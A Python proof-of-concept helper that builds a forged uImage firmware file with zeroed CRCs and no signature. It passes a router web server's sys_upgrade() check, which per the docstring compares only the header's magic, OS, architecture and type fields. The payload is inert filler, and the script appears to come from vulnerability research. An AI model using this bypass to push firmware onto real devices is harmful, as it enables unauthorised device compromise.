#!/usr/bin/env python3
"""Build the forged uImage used by the B04-13 PoC (same bytes as poc/emu/run_poc.py posts).

The 64-byte uImage header carries only what /usr/sbin/httpd sys_upgrade() compares:
magic 0x27051956, ih_os=5, ih_arch=5 (MIPS), ih_type=2 (kernel). The header CRC and the
data CRC are left at ZERO and the payload is arbitrary data (no kernel, no signature).
usage: make_forged_image.py [out.bin]      -> prints size and md5
"""
import hashlib, struct, sys
out = sys.argv[1] if len(sys.argv) > 1 else 'forged_uimage.bin'
payload = (b'B04-13 FORGED PAYLOAD - not a kernel, no signature, CRC fields are zero\n'
           + b''.join(struct.pack('>I', i) for i in range(0x3000)))
hdr = struct.pack('>IIIIIIIBBBB32s', 0x27051956, 0, 0, len(payload), 0x80001000, 0x8000F500,
                  0, 5, 5, 2, 0, b'FORGED-B04-13')
data = hdr + payload
open(out, 'wb').write(data)
print('%s: %d bytes (64-byte header + %d payload), md5 %s' % (out, len(data), len(payload), hashlib.md5(data).hexdigest()))
